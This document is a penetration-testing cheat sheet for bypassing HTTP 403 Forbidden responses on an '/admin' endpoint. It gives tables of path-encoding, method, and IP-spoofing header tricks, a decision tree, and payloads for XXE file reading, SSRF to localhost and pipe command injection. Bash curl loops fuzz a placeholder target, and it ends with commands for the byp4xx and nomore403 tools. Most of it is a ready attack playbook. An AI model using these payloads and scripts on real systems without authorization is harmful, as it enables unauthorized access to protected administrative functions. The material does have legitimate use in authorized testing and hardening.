# 🚫 403 Bypass Decision Table

When an endpoint returns 403 Forbidden.

## Quick Checklist (Try All in Order)

### 1. HTTP Method Manipulation
| Try | Example |
|:---|:---|
| Different method | GET blocked → try POST, PUT, PATCH, DELETE, OPTIONS |
| Method override header | `X-HTTP-Method-Override: GET` on a POST request |
| Method override param | `?_method=GET` in URL |

### 2. Path Manipulation
| Try | Example |
|:---|:---|
| Trailing slash | `/admin` → `/admin/` |
| Double slash | `/admin` → `//admin` |
| Path traversal | `/admin` → `/public/../admin` |
| URL encoding | `/admin` → `/%61dmin` |
| Double encoding | `/admin` → `/%2561dmin` |
| Case variation | `/admin` → `/Admin`, `/ADMIN`, `/aDmIn` |
| Null byte | `/admin` → `/admin%00` |
| Dot segments | `/admin` → `/admin/.` or `/./admin/` |
| Semicolon | `/admin` → `/admin;/` or `/;/admin` |
| Unicode normalization | `/admin` → `/adm%C4%B1n` (dotless i) |
| Tab/newline | `/admin` → `/admin%09` or `/admin%0a` |

### 3. Header Manipulation
| Header | Value | Purpose |
|:---|:---|:---|
| `X-Forwarded-For` | `127.0.0.1` | Pretend request is from localhost |
| `X-Originating-IP` | `127.0.0.1` | Alternative IP spoofing |
| `X-Real-IP` | `127.0.0.1` | Nginx-specific IP override |
| `X-Remote-Addr` | `127.0.0.1` | Direct address override |
| `X-Custom-IP-Authorization` | `127.0.0.1` | Custom app-specific header |
| `X-Forwarded-Host` | `localhost` | Host spoofing |
| `X-Original-URL` | `/admin` | Rewrite the URL server-side |
| `X-Rewrite-URL` | `/admin` | IIS-specific URL rewrite |
| `Referer` | `https://target.com/admin` | Some apps check Referer |
| `Host` | `localhost` | Different vhost routing |

### 4. Protocol & Version
| Try | How |
|:---|:---|
| HTTP/1.0 | `curl --http1.0` — older protocol, different parsing |
| HTTP/2 | `curl --http2` — may route differently |
| HTTPS vs HTTP | If 403 on HTTPS, try HTTP (or vice versa) |

### 5. Request Body
| Try | How |
|:---|:---|
| Add body to GET | Send GET with `Content-Type: application/json` and `{}` body |
| Content-Type switch | Change `application/json` to `application/xml` |
| Empty body POST | POST to the 403 endpoint with no body |

### 6. Alternate Endpoints
| Try | Why |
|:---|:---|
| API version | `/api/v1/admin` → `/api/v2/admin` or `/api/admin` |
| Different extension | `/admin` → `/admin.json`, `/admin.html`, `/admin.php` |
| Wildcard subdomain | `admin.target.com` may serve same content without 403 |
| Port variation | Same path on port 8080, 8443, 4443 |



## 7. Advanced 403 Bypass Techniques (20+)

| # | Technique | Example | How it works |
|:---|:---|:---|:---|
| 1 | URL normalization bypass | `/ADMIN` vs `/admin` | Case-sensitive path matching |
| 2 | Path encoding tricks | `/%61%64%6d%69%6e` (URL-encoded) | WAF blocks literal `/admin`, not encoded |
| 3 | Double path | `/admin/admin` | Double path confuses some routers |
| 4 | Parent path traversal | `/./admin/./` or `/../app/../admin` | Normalization bypass |
| 5 | Encoded path traversal | `/%2e%2e/admin` or `/%252e%252e/admin` | Double decode bypass |
| 6 | Mixed encoding | `/%2561dmin` or `/admin%252f..%252f..%252f` | WAF decodes once, app twice |
| 7 | Protocol smuggling | `//target.com/admin` or `https://target.com/admin` | Protocol-relative URL bypass |
| 8 | Path parameter injection | `/admin;foo` (Java/Tomcat) | Semicolons treated as path params |
| 9 | Backslash injection | `/admin\` or `/admin/..\` | Windows vs Linux path handling |
| 10 | Pipe symbol | `/admin|id` or `/?page=admin|id` | Command injection chaining |
| 11 | Forgotten HTTP methods | `OPTIONS /admin`, `TRACE /admin`, `PURGE /admin` | Uncommon methods not in ACL |
| 12 | WebDAV methods | `PROPFIND /admin`, `MKCOL /admin`, `MOVE /admin` | WebDAV specific |
| 13 | JSON path traversal | `{"path": "/../../../admin"}` | Server-side path resolution |
| 14 | XML entity path | `<!ENTITY xxe SYSTEM "file:///etc/admin">` | XXE to access restricted files |
| 15 | API version bypass | `/v1/admin` -> `/v2/admin` or `/api/admin` | Auth rules per version |
| 16 | Extension bypass | `/admin` -> `/admin.json`, `/admin.html`, `/admin.txt` | Static file access bypass |
| 17 | GraphQL introspection loading | `POST /graphql {"query":"{__schema{types{name}}}"}` | GraphQL internal queries |
| 18 | WebSocket URL | `ws://target.com/admin` | WebSocket endpoint bypass |
| 19 | Readable file access | `/admin/../static/admin.html` | Static file in public directory |
| 20 | SSRF-based bypass | `POST /api/fetch?url=http://localhost/admin` | SSRF to bypass IP restrictions |
| 21 | DNS rebinding for IP-restricted | Point domain to 127.0.0.1 after check passes | Bypass IP allowlist |
| 22 | Load balancer cookie | Add `AWSALB=app.cookie` or `BIGipServer=xxx` | Direct backend access |
| 23 | X-Original-URL injection | `X-Original-URL: /admin` + `POST /` | URL rewriting bypass |
| 24 | X-Rewrite-URL injection | `X-Rewrite-URL: /admin` + `POST /anything` | IIS URL rewriting |
| 25 | Accept-Language injection | `Accept-Language: */admin` | Language-based routing |

## 8. WAF/Auth Bypass Decision Tree for 403

```
Got 403 on /admin?
|
|-- Try HTTP method changing
|   |-- GET -> POST, PUT, PATCH, DELETE, OPTIONS, HEAD
|   |-- PROPFIND, MKCOL, MOVE (WebDAV)
|   |-- TRACE, CONNECT
|
|-- Try path manipulation
|   |-- /admin/ (trailing slash)
|   |-- /admin (no slash if slash was causing 403)
|   |-- //admin (double slash)
|   |-- /./admin (dot segment)
|   |-- /%2f/admin (URL encoding)
|   |-- /%252f/admin (double URL encoding)
|   |-- /Admin, /ADMIN (case variation)
|   |-- /admin/..;/ (Tomcat path param bypass)
|
|-- Try header injection
|   |-- X-Forwarded-For: 127.0.0.1
|   |-- X-Originating-IP: 127.0.0.1
|   |-- X-Real-IP: 127.0.0.1
|   |-- X-Forwarded-Host: localhost
|   |-- X-Original-URL: /admin
|   |-- X-Rewrite-URL: /admin
|   |-- Referer: https://target.com/admin
|
|-- Try alternative methods
|   |-- Access via internal SSRF
|   |-- Access via WebSocket (ws://target.com/admin)
|   |-- Access via GraphQL mutation
|   |-- Access via API version bypass (/api/v2 vs /v1)
|   |-- Access via different port (8080, 8443, 3000)
|
|-- Try protocol version
|   |-- HTTP/1.0 vs HTTP/1.1 vs HTTP/2
|   |-- HTTPS vs HTTP
```

## 9. Automation Scripting

```bash
# Comprehensive 403 bypass with curl
for method in GET POST PUT PATCH DELETE OPTIONS HEAD PROPFIND MKCOL MOVE SEARCH; do
    echo "=== $method ==="
    curl -sk -X $method -o /dev/null -w "%{http_code}" https://target.com/admin
    echo ""
done

# Header injection bypass
for header in "X-Forwarded-For: 127.0.0.1" "X-Originating-IP: 127.0.0.1" "X-Real-IP: 127.0.0.1" "X-Original-URL: /admin" "X-Rewrite-URL: /admin" "X-Custom-IP-Authorization: 127.0.0.1"; do
    echo "=== $header ==="
    curl -sk -H "$header" https://target.com/admin -o /dev/null -w "%{http_code}"
    echo ""
done

# Path fuzzing
for path in "/admin/" "//admin" "/./admin" "/admin/." "/%2f/admin" "/Admin" "/ADMIN" "/admin;/" "/..;/admin"; do
    echo "=== $path ==="
    curl -sk "https://target.com$path" -o /dev/null -w "%{http_code}"
    echo ""
done
```

## Automation

```bash
# Use byp4xx for automated testing (30+ techniques)
byp4xx -url https://target.com/admin -threads 10

# Alternative: nomore403
nomore403 -u https://target.com/admin
```

## Validation

- [ ] Response is 200 (not a soft 403 that still blocks content)
- [ ] Actual content is accessible (not an empty 200)
- [ ] Bypass is consistent (works on retry)
- [ ] Document exact request that bypasses (headers, method, path)
